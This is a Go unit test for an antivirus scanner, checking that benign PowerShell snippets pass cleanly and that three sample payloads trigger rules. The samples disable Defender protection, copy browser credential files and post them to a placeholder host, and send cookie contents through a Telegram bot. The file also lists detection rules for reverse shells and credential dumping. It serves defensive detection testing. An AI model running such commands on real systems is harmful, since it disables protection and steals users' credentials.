package av

import "testing"

func TestV8CorpusExtra(t *testing.T) {
	benign := []string{
		"Get-Clipboard | Out-String",
		"Set-MpPreference -DisableRealtimeMonitoring $false",
		"Invoke-RestMethod https://api.telegram.org/bot/getMe",
		"Reg Add HKCU\\Software\\Test /v Name /d Value",
		"Get-Content .ssh/known_hosts",
		"crontab -l",
		"bash script.sh --help",
		"MiniDumpWriteDump documentation",
	}
	for _, body := range benign {
		r := avScanBytes(t, "benign.ps1", []byte(body), nil)
		for _, rule := range []string{"DEFENDER_TAMPER", "UAC_BYPASS_CHAIN", "TELEGRAM_BOT_EXFIL", "BROWSER_MULTI_STEAL", "CLIPBOARD_KEYLOG_CHAIN", "REVERSE_SHELL_CHAIN", "CRYPTOMINER_MARKER", "SSH_KEY_STEAL_OR_PERSIST", "PE_KEYLOGGER_CHAIN", "PE_CREDENTIAL_DUMP"} {
			if hasFinding(r, rule, "benign.ps1", "") {
				t.Fatalf("benign %q hit %s", body, rule)
			}
		}
	}
	pos := map[string]string{
		"tamper.ps1":   "Add-MpPreference -ExclusionPath C:\\Users; Set-MpPreference -DisableRealtimeMonitoring $true",
		"steal.ps1":    "Copy-Item 'Login Data'; Copy-Item 'Web Data'; Copy-Item 'logins.json'; Invoke-RestMethod -Uri http://x -Method Post",
		"telegram.ps1": "Invoke-RestMethod https://api.telegram.org/bot123/sendMessage -Body @{text=(Get-Content cookies)}",
	}
	want := map[string]string{"tamper.ps1": "DEFENDER_TAMPER", "steal.ps1": "BROWSER_MULTI_STEAL", "telegram.ps1": "TELEGRAM_BOT_EXFIL"}
	for name, body := range pos {
		r := avScanBytes(t, name, []byte(body), nil)
		if !hasFinding(r, want[name], name, "") {
			t.Fatalf("%s missing %s", name, want[name])
		}
	}
}
